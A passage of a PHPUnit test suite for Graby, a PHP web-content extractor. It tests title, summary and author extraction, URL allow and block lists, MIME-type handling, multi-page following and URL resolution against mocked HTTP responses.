<?php

declare(strict_types=1);

namespace Tests\Graby;

use Graby\Config\ContentLinks;
use Graby\Config\ContentTypeAction;
use Graby\Extractor\ContentExtractorConfig;
use Graby\Graby;
use Graby\GrabyConfig;
use Graby\SiteConfig\ConfigBuilderConfig;
use GuzzleHttp\Psr7\Response;
use GuzzleHttp\Psr7\Uri;
use Http\Mock\Client as HttpMockClient;
use Monolog\Handler\TestHandler;
use Monolog\Logger;
use PHPUnit\Framework\TestCase;
use Symfony\Bridge\PhpUnit\DnsMock;

class GrabyTest extends TestCase
{
    /**
     * A human IPv4 corresponding to example.com.
     */
    public const AN_IPV4 = '93.184.216.34';

    /**
     * Parsing method inspired from Twig_Test_IntegrationTestCase.
     *
     * @return iterable<array{url: string, urlEffective: string, header: string, language: string, author: string, title: string, summary: string, rawContent: string, rawContent2: string, parsedContent: string}>
     */
    public function dataForFetchContent(): iterable
    {
        $fileFixtureIterator = new \RecursiveIteratorIterator(
            new \RecursiveDirectoryIterator(__DIR__ . '/fixtures/sites/'),
            \RecursiveIteratorIterator::LEAVES_ONLY
        );
        foreach ($fileFixtureIterator as $file) {
            if ('test' !== $file->getExtension()) {
                continue;
            }

            $test = (string) file_get_contents($file->getRealpath());

            $parses = preg_match('/-----URL-----\s*(?P<url>.*?)\s*-----URL_EFFECTIVE-----\s*(?P<url_effective>.*?)\s*-----HEADER-----\s*(?P<header>.*?)\s*-----LANGUAGE-----\s*(?P<language>.*?)\s*-----AUTHOR-----\s*(?P<author>.*?)\s*-----TITLE-----\s*(?P<title>.*?)\s*-----SUMMARY-----\s*(?P<summary>.*?)\s*-----RAW_CONTENT-----\s*(?P<raw_content>.*?)\s*(?:------RAW_CONTENT2-----\s*(?P<raw_content2>.*?)\s*)?----PARSED_CONTENT-----\s*(?P<parsed_content>.*)\s*/sx', $test, $match);
            \assert(1 === $parses, \sprintf('File %s does not match the required pattern', $file->getRealpath()));

            yield [
                'url' => $match['url'],
                'urlEffective' => $match['url_effective'],
                'header' => $match['header'],
                'language' => $match['language'],
                'author' => $match['author'],
                'title' => $match['title'],
                'summary' => $match['summary'],
                'rawContent' => $match['raw_content'],
                'rawContent2' => $match['raw_content2'],
                'parsedContent' => $match['parsed_content'],
            ];
        }
    }

    /**
     * @requires function tidy_parse_string
     *
     * @dataProvider dataForFetchContent
     */
    public function testFetchContent(string $url, string $urlEffective, string $header, string $language, string $author, string $title, string $summary, string $rawContent, string $rawContent2, string $parsedContent): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(200, ['Content-Type' => $header], $rawContent));
        $httpMockClient->addResponse(new Response(200, ['Content-Type' => $header], (!empty($rawContent2)) ? $rawContent2 : $rawContent));

        $graby = new Graby(
            new GrabyConfig(
                xssFilter: false,
                extractor: new ContentExtractorConfig(
                    configBuilder: new ConfigBuilderConfig(
                        siteConfig: [
                            __DIR__ . '/fixtures/site_config',
                        ],
                    ),
                ),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent($url);

        $this->assertSame($urlEffective, (string) $res->getEffectiveResponse()->getEffectiveUri(), 'Same url');
        $this->assertSame($title, $res->getTitle(), 'Same title');
        $this->assertSame($summary, $res->getSummary(), 'Same summary');

        if ($language) {
            $this->assertSame($language, $res->getLanguage());
        } else {
            $this->assertEmpty($res->getLanguage(), 'language not empty; got ' . $res->getLanguage());
        }

        if ($author) {
            $this->assertSame([$author], $res->getAuthors());
        } else {
            $this->assertEmpty($res->getAuthors(), 'authors not empty; got ' . var_export($res->getAuthors(), true));
        }

        $this->assertSame($parsedContent, $res->getHtml(), 'Same html');

        $this->assertStringContainsString('text/html', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @return iterable<array{string, string}>
     */
    public function dataForAllowed(): iterable
    {
        return [
            ['feed://wikipedia.org', 'http://wikipedia.org'],
            ['www.wikipedia.org', 'http://www.wikipedia.org'],
        ];
    }

    /**
     * @dataProvider dataForAllowed
     */
    public function testAllowedUrls(string $url, string $urlChanged): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(301, ['Location' => $urlChanged]));
        $httpMockClient->addResponse(new Response(200));

        $graby = new Graby(
            new GrabyConfig(
                allowedUrls: ['wikipedia.org', 'wikimedia.com'],
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent($url);

        $this->assertSame((string) $res->getEffectiveResponse()->getEffectiveUri(), $urlChanged);
    }

    /**
     * @return iterable<array{string}>
     */
    public function dataForBlocked(): iterable
    {
        return [
            ['feed://lexpress.fr'],
            ['www.t411.io'],
        ];
    }

    /**
     * @dataProvider dataForBlocked
     */
    public function testBlockedUrls(string $url): void
    {
        $this->expectException(\Exception::class);
        $this->expectExceptionMessage('is not allowed to be parsed.');

        $graby = new Graby(new GrabyConfig(
            blockedUrls: ['t411.io', 'lexpress.fr'],
        ));

        $graby->fetchContent($url);
    }

    /**
     * @return iterable<array{string}>
     */
    public function dataForNotValid(): iterable
    {
        return [
            ['http://lexpress devant.fr'],
            ['http://user@:80'],
            ['http://cest^long.fr'],
        ];
    }

    /**
     * @dataProvider dataForNotValid
     */
    public function testNotValidUrls(string $url): void
    {
        $this->expectException(\InvalidArgumentException::class);

        $graby = new Graby();
        $graby->fetchContent($url);
    }

    public function testBlockedUrlsAfterFetch(): void
    {
        $this->expectException(\Exception::class);
        $this->expectExceptionMessage('is not allowed to be parsed.');

        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(200));

        $graby = new Graby(
            new GrabyConfig(
                blockedUrls: ['t411.io'],
            ),
            $httpMockClient,
        );

        $graby->fetchContent('t411.io');
    }

    public function testMimeTypeActionLink(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(200, ['Content-Type' => 'image/jpeg']));

        $graby = new Graby(new GrabyConfig(xssFilter: false), $httpMockClient);

        $res = $graby->fetchContent('http://example.com/my%20awesome%20image.jpg');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('Image', $res->getTitle());
        $this->assertSame('<a href="http://example.com/my%20awesome%20image.jpg"><img src="http://example.com/my%20awesome%20image.jpg" alt="Image" /></a>', $res->getHtml());
        $this->assertSame('http://example.com/my%20awesome%20image.jpg', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertEmpty($res->getSummary());
        $this->assertSame('image/jpeg', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    public function testMimeTypeActionExclude(): void
    {
        $this->expectException(\Exception::class);
        $this->expectExceptionMessage('is blocked by mime action.');

        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'application/x-msdownload']
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'application/x-msdownload']
        ));

        $graby = new Graby(
            new GrabyConfig(
                contentTypeExc: [
                    'application/x-msdownload' => ['action' => ContentTypeAction::Exclude, 'name' => 'we do not want virus'],
                ],
            ),
            $httpMockClient,
        );

        $graby->fetchContent('http://example.com/virus.exe');

        $this->assertCount(2, $httpMockClient->getRequests());
        $this->assertSame('HEAD', $httpMockClient->getRequests()[0]->getMethod());
        $this->assertSame('GET', $httpMockClient->getRequests()[1]->getMethod());
    }

    /**
     * @return iterable<array{string, string, string, string, string}>
     */
    public function dataForExtension(): iterable
    {
        return [
            ['http://example.com/test.jpg', 'image/jpeg', 'Image', '', '<a href="http://example.com/test.jpg"><img src="http://example.com/test.jpg" alt="Image" /></a>'],
        ];
    }

    /**
     * @dataProvider dataForExtension
     */
    public function testAssetExtension(string $url, string $header, string $title, string $summary, string $html): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => $header]
        ));

        $graby = new Graby(new GrabyConfig(xssFilter: false), $httpMockClient);

        $res = $graby->fetchContent($url);

        $this->assertCount(1, $httpMockClient->getRequests());
        $this->assertSame('HEAD', $httpMockClient->getRequests()[0]->getMethod());
        $this->assertEmpty($res->getLanguage());
        $this->assertSame($title, $res->getTitle());
        $this->assertSame($html, $res->getHtml());
        $this->assertSame($url, (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame($summary, $res->getSummary());
        $this->assertSame($header, $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    public function testAssetExtensionPDF(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'application/pdf'],
            (string) file_get_contents(__DIR__ . '/fixtures/document1.pdf')
        ));

        $graby = new Graby(client: $httpMockClient);

        $res = $graby->fetchContent('http://example.com/test.pdf');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('Document1', $res->getTitle());
        $this->assertStringContainsString('Document title', $res->getHtml());
        $this->assertStringContainsString('Morbi vulputate tincidunt', $res->getHtml());
        $this->assertStringContainsString('http://example.com/test.pdf', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertNotNull($res->getSummary());
        $this->assertStringContainsString('Document title Calibri : Lorem ipsum dolor sit amet', $res->getSummary());
        $this->assertSame('application/pdf', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    public function testAssetExtensionZIP(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'application/zip']
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'application/zip']
        ));

        $graby = new Graby(client: $httpMockClient);

        $res = $graby->fetchContent('https://github.com/nathanaccidentally/Cydia-Repo-Template/archive/master.zip');

        $this->assertCount(2, $httpMockClient->getRequests());
        $this->assertSame('HEAD', $httpMockClient->getRequests()[0]->getMethod());
        $this->assertSame('GET', $httpMockClient->getRequests()[1]->getMethod());

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('ZIP', $res->getTitle());
        $this->assertStringContainsString('<a href="https://github.com/nathanaccidentally/Cydia-Repo-Template/archive/master.zip">Download ZIP</a>', $res->getHtml());
        $this->assertSame('application/zip', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    public function testAssetExtensionPDFWithArrayDetails(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'application/pdf'],
            (string) file_get_contents(__DIR__ . '/fixtures/Document1_pdfcreator.pdf')
        ));
        $graby = new Graby(client: $httpMockClient);

        $res = $graby->fetchContent('http://example.com/test.pdf');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('2013-09-01T22:20:38+02:00', $res->getDate());
        $this->assertSame(['Sebastien MALOT'], $res->getAuthors());
        $this->assertSame('Document1', $res->getTitle());
        $this->assertStringContainsString('orem ipsum dolor sit amet', $res->getHtml());
        $this->assertStringContainsString('http://example.com/test.pdf', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertNotNull($res->getSummary());
        $this->assertStringContainsString('orem ipsum dolor sit amet', $res->getSummary());
        $this->assertSame('application/pdf', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    public function testAssetExtensionTXT(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(200, ['Content-Type' => 'text/plain'], 'plain text :)'));

        $graby = new Graby(client: $httpMockClient);

        $res = $graby->fetchContent('http://example.com/test.txt');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('Plain text', $res->getTitle());
        $this->assertSame('<pre>plain text :)</pre>', $res->getHtml());
        $this->assertSame('http://example.com/test.txt', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('plain text :)', $res->getSummary());
        $this->assertSame('text/plain', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    public function testInvalidUtf8AfterXssCleanup(): void
    {
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(200, ['Content-Type' => 'text/plain; charset=utf-8'], "<f-\t•>"));

        $graby = new Graby(client: $httpMockClient);

        $res = $graby->fetchContent('http://example.com/test.txt');

        $this->assertTrue(mb_check_encoding($res->getHtml(), 'UTF-8'));
    }

    /**
     * @return iterable<array{string, string, string}>
     */
    public function dataForSinglePage(): iterable
    {
        return [
            'single_page_link will return a string (ie the text content of <a> node)' => ['singlepage1.com', 'http://singlepage1.com/printed%20view', 'http://moreintelligentlife.com/print/content'],
            'single_page_link will return the a node' => ['singlepage2.com', 'http://singlepage2.com/print/content', 'http://singlepage2.com/print/content'],
            'single_page_link will return the href from a node' => ['singlepage3.com', 'http://singlepage3.com/print/content', 'http://singlepage3.com/print/content'],
            'single_page_link will return nothing useful' => ['singlepage4.com', 'http://singlepage4.com', 'http://singlepage4.com/print/content'],
            'single_page_link will return the href from a node BUT the single page url will be the same' => ['singlepage3.com/print/content', 'http://singlepage3.com/print/content', 'http://singlepage3.com/print/content'],
        ];
    }

    /**
     * @group dns-sensitive
     *
     * @dataProvider dataForSinglePage
     */
    public function testSinglePage(string $url, string $expectedUrl, string $singlePageUrl): void
    {
        DnsMock::withMockedHosts([
            'singlepage1.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
            'singlepage2.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
            'singlepage3.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
            'singlepage4.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
            'moreintelligentlife.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
        ]);

        $httpMockClient = new HttpMockClient();
        $response = new Response(
            200,
            [
                'Content-Type' => 'text/html',
                'Content-Language' => 'en',
            ],
            <<<"HTML"
                <html><h1 class="print-title">my title</h1><div class="print-submitted">my content</div><ul>
                <li class="service-links-print">
                    <a href="$singlePageUrl" class="service-links-print">printed view</a>
                </li></ul></html>
                HTML
        );
        $httpMockClient->addResponse($response);
        $httpMockClient->addResponse($response);

        $graby = new Graby(
            new GrabyConfig(
                contentLinks: ContentLinks::Footnotes,
                extractor: new ContentExtractorConfig(configBuilder: new ConfigBuilderConfig(
                    siteConfig: [__DIR__ . '/fixtures/site_config'],
                )),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('http://' . $url);

        $this->assertSame('en', $res->getLanguage());
        $this->assertSame('my title', $res->getTitle());
        $this->assertSame('my content', $res->getHtml());
        $this->assertSame($expectedUrl, (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('my content', $res->getSummary());
        $this->assertStringContainsString('text/html', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @group dns-sensitive
     */
    public function testSinglePageMimeAction(): void
    {
        DnsMock::withMockedHosts([
            'singlepage1.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
        ]);

        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h1 class="print-title">my title</h1><div class="print-submitted">my content</div><ul><li class="service-links-print"><a href="http://moreintelligentlife.com/print/content" class="service-links-print">printed view</a></li></ul></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'image/jpeg'],
            '<html><h1 class="print-title">my title</h1><div class="print-submitted">my content</div><ul><li class="service-links-print"><a href="http://moreintelligentlife.com/print/content" class="service-links-print">printed view</a></li></ul></html>'
        ));

        $graby = new Graby(
            new GrabyConfig(
                xssFilter: false,
                extractor: new ContentExtractorConfig(configBuilder: new ConfigBuilderConfig(
                    siteConfig: [__DIR__ . '/fixtures/site_config'],
                )),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('http://singlepage1.com/data.jpg');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('Image', $res->getTitle());
        $this->assertSame('<a href="http://singlepage1.com/data.jpg"><img src="http://singlepage1.com/data.jpg" alt="Image" /></a>', $res->getHtml());
        $this->assertSame('http://singlepage1.com/data.jpg', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('', $res->getSummary());
        $this->assertSame('image/jpeg', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    public function testSinglePageReloadSiteConfig(): void
    {
        DnsMock::withMockedHosts([
            'singlepage2.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
            'singlepage5.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
        ]);

        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h1 class="print-title">my title</h1><div class="print-submitted">my singlepage2</div><ul><li class="service-links-print"><a href="http://singlepage5.com/hello" class="service-links-print">printed view</a></li></ul></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h1 class="print-title">my title</h1><div class="main-article">my singlepage5</div></html>'
        ));

        $graby = new Graby(
            new GrabyConfig(
                debug: true,
                xssFilter: false,
                extractor: new ContentExtractorConfig(configBuilder: new ConfigBuilderConfig(
                    siteConfig: [__DIR__ . '/fixtures/site_config'],
                )),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('http://singlepage2.com/hello');

        $this->assertStringContainsString('my singlepage5', $res->getHtml());
        $this->assertSame('http://singlepage5.com/hello', (string) $res->getEffectiveResponse()->getEffectiveUri());
    }

    /**
     * @group dns-sensitive
     */
    public function testMultiplePageOk(): void
    {
        DnsMock::withMockedHosts([
            'multiplepage1.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
        ]);
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="multiplepage1.com">next page</a></li></ul></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div></html>'
        ));

        $graby = new Graby(
            new GrabyConfig(
                contentLinks: ContentLinks::Footnotes,
                extractor: new ContentExtractorConfig(configBuilder: new ConfigBuilderConfig(
                    siteConfig: [__DIR__ . '/fixtures/site_config'],
                )),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('http://multiplepage1.com');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('my title', $res->getTitle());
        $this->assertSame('my content<div>my content</div>', $res->getHtml());
        $this->assertSame('http://multiplepage1.com', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('my content my content', $res->getSummary());
        $this->assertStringContainsString('text/html', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @group dns-sensitive
     */
    public function testMultiplePageMimeAction(): void
    {
        DnsMock::withMockedHosts([
            'multiplepage1.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
        ]);
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="multiplepage1.com/data.pdf">next page</a></li></ul></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'application/pdf'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div></html>'
        ));

        $graby = new Graby(
            new GrabyConfig(
                contentLinks: ContentLinks::Footnotes,
                extractor: new ContentExtractorConfig(configBuilder: new ConfigBuilderConfig(
                    siteConfig: [__DIR__ . '/fixtures/site_config'],
                )),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('http://multiplepage1.com');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('my title', $res->getTitle());
        $this->assertStringContainsString('This article appears to continue on subsequent pages which we could not extract', $res->getHtml());
        $this->assertSame('http://multiplepage1.com', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('my content This article appears to continue on subsequent pages which we could not extract', $res->getSummary());
        $this->assertSame('application/pdf', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @group dns-sensitive
     */
    public function testMultiplePageExtractFailed(): void
    {
        DnsMock::withMockedHosts([
            'multiplepage1.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
        ]);
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="multiplepage1.com">next page</a></li></ul></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            ''
        ));

        $graby = new Graby(
            new GrabyConfig(
                contentLinks: ContentLinks::Footnotes,
                extractor: new ContentExtractorConfig(configBuilder: new ConfigBuilderConfig(
                    siteConfig: [__DIR__ . '/fixtures/site_config'],
                )),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('http://multiplepage1.com');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('my title', $res->getTitle());
        $this->assertStringContainsString('This article appears to continue on subsequent pages which we could not extract', $res->getHtml());
        $this->assertSame('http://multiplepage1.com', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('my content This article appears to continue on subsequent pages which we could not extract', $res->getSummary());
        $this->assertStringContainsString('text/html', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @group dns-sensitive
     */
    public function testMultiplePageBadAbsoluteUrl(): void
    {
        DnsMock::withMockedHosts([
            'multiplepage1.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
        ]);
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="/:/">next page</a></li></ul></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="/:/">next page</a></li></ul></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div></html>'
        ));

        $graby = new Graby(
            new GrabyConfig(
                contentLinks: ContentLinks::Footnotes,
                extractor: new ContentExtractorConfig(configBuilder: new ConfigBuilderConfig(
                    siteConfig: [__DIR__ . '/fixtures/site_config'],
                )),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('http://multiplepage1.com');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('my title', $res->getTitle());
        $this->assertStringContainsString('This article appears to continue on subsequent pages which we could not extract', $res->getHtml());
        $this->assertSame('http://multiplepage1.com', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('my content This article appears to continue on subsequent pages which we could not extract', $res->getSummary());
        $this->assertStringContainsString('text/html', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @group dns-sensitive
     */
    public function testMultiplePageSameUrl(): void
    {
        DnsMock::withMockedHosts([
            'multiplepage1.com' => [['type' => 'A', 'ip' => self::AN_IPV4]],
        ]);
        $httpMockClient = new HttpMockClient();
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="http://multiplepage1.com">next page</a></li></ul></html>'
        ));
        $httpMockClient->addResponse(new Response(
            200,
            ['Content-Type' => 'text/html'],
            '<html><h2 class="primary">my title</h2><div class="story">my content</div><ul><li class="next"><a href="http://multiplepage1.com">next page</a></li></ul></html>'
        ));

        $graby = new Graby(
            new GrabyConfig(
                contentLinks: ContentLinks::Footnotes,
                extractor: new ContentExtractorConfig(configBuilder: new ConfigBuilderConfig(
                    siteConfig: [__DIR__ . '/fixtures/site_config'],
                )),
            ),
            $httpMockClient,
        );

        $res = $graby->fetchContent('http://multiplepage1.com');

        $this->assertEmpty($res->getLanguage());
        $this->assertSame('my title', $res->getTitle());
        $this->assertStringContainsString('This article appears to continue on subsequent pages which we could not extract', $res->getHtml());
        $this->assertSame('http://multiplepage1.com', (string) $res->getEffectiveResponse()->getEffectiveUri());
        $this->assertSame('my content This article appears to continue on subsequent pages which we could not extract', $res->getSummary());
        $this->assertStringContainsString('text/html', $res->getEffectiveResponse()->getResponse()->getHeaderLine('content-type'));
        $this->assertEmpty($res->getImage());
        $this->assertFalse($res->getIsNativeAd());
    }

    /**
     * @return iterable<array{string, int, ?string, string}>
     */
    public function dataForExcerpt(): iterable
    {
        return [
            ['hello you are fine', 35, null, 'hello you are fine'],
            ['hello you are fine ok ?', 14, null, 'hello you are fine'],
            // breakpoint in on the last word, won't add separator
            ['hello you are fine', 16, '...', 'hello you are fine'],
            ['hello "you" are fine', 15, '...', 'hello "you" are...'],
            ['hello <p>you</p> are fine', 13, '...', 'hello you are...'],
            ["hello you\n are fine", 13, '...', 'hello you are...'],
            [\chr(0xC2) . \chr(0xA0) . 'hello you are fine', 13, '...', 'hello you are...'],
            ['hello you are fine' . \chr(0xC2) . \chr(0xA0), 13, '...', 'hello you are...'],
        ];
    }

    /**
     * @dataProvider dataForExcerpt
     */
    public function testGetExcerpt(string $text, int $length, ?string $separator, string $expectedResult): void
    {
        $graby = new Graby();

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('getExcerpt');

        $res = $method->invokeArgs($graby, [$text, $length, $separator]);

        $this->assertSame($expectedResult, $res);
    }

    /**
     * @return iterable<array{string, string, ?string}>
     */
    public function dataForMakeAbsoluteStr(): iterable
    {
        return [
            ['example.org', '/test', null],
            ['http://example.org', '/test', 'http://example.org/test'],
            ['http://example.org', '', null],
            ['http://example.org//test', 'super', 'http://example.org//super'],
            ['http://example.org//test', 'http://sample.com', 'http://sample.com'],
            ['http://example.org/?d=2021/helloworld', 'img/foobar.jpg', 'http://example.org/img/foobar.jpg'],
            ['http://example.org/folder/page.html', 'visual.jpg', 'http://example.org/folder/visual.jpg'],
            ['http://example.org/page', 'visual.jpg', 'http://example.org/visual.jpg'],
            ['http://example.org/folder/', '../visual.jpg', 'http://example.org/visual.jpg'],
        ];
    }

    /**
     * @dataProvider dataForMakeAbsoluteStr
     */
    public function testMakeAbsoluteStr(string $base, string $url, ?string $expectedResult): void
    {
        $graby = new Graby();

        $reflection = new \ReflectionClass($graby::class);
        $method = $reflection->getMethod('makeAbsoluteStr');

        $res = $method->invokeArgs($graby, [new Uri($base), $url]);

        $this->assertSame($expectedResult, null === $res ? $res : (string) $res);
    }

    /**
     * @return iterable<array{string, string, string, string, string}>
     */
    public function dataForMakeAbsoluteAttr(): iterable
    {
        return [
            ['http://example.org', '<a href="/lol">test</a>', 'href', 'href', 'http://example.org/lol'],
            ['http://example.org', '<img src="/lol.jpg">test</img>', 'src', 'src', 'http://example.org/lol.jpg'],
            ['http://example.org', '<img src=" /path/to/image.jpg" />', 'src', 'src', 'http://example.org/path/to/image.jpg'],
            ['http://example.org', '<a href="/lol">test</a>', 'src', 'src', ''],
            ['http://example.org', '<iframe src="/lol" />', 'src', 'src', 'http://example.org/lol'],
            ['http://example.org', '<a href="#fn-ref-23">1</a>', 'href', 'href', '#fn-ref-23'],
            ['http://example.org', '<a href="http://Alors que de nombreux indicateurs ont viré au rouge ces derniers mois, voilà une courbe qui regarde vers le haut. Le nombre de demandeurs d’emploi inscrits en formation atteint des sommets. En janvier 2021 par exemple, 110 000 chômeurs sont entrés en formation, soit 87 % de plus qu’en janvier 2020. On doit cette bonne nouvelle aux acteurs de la formation, qui ont mis le bleu de chauffe. Depuis le début de l’année, les formations financées par les conseils régionaux ont progressé de 16 %, et celles de Pôle Emploi de 48 %. Mais l’explication principale vient de la montée en puissance du Compte personnel de formation (CPF). Depuis début 2021, il est responsable de 39 % des inscriptions en formation, soit une hausse de 163 % par rapport à 2020.  Il est encore trop tôt pour tirer un bilan complet de ce nouveau visage de la formation. Mais il convient de rester vigilant avant de s’en réjouir, car pour le moment, les bénéficiaires d’une formation CPF sont plus qualifiés et moins éloignés de l’emploi que dans les formations habituelles, explique Pôle Emploi. Les formations financées via la mobilisation du CPF ont également davantage pour objectif « le perfectionnement et l’élargissement de compétences » que dans les anciens dispositifs. Dans la mesure où la crise va durablement affaiblir certains secteurs, et en faire émerger d’autres, il n’est pas garanti que les formations de perfectionnement soient suffisantes.  Vincent Grimault  En savoir plus : Formation professionnelle : pourquoi ça marche si mal">Test</a>', 'href', 'href', 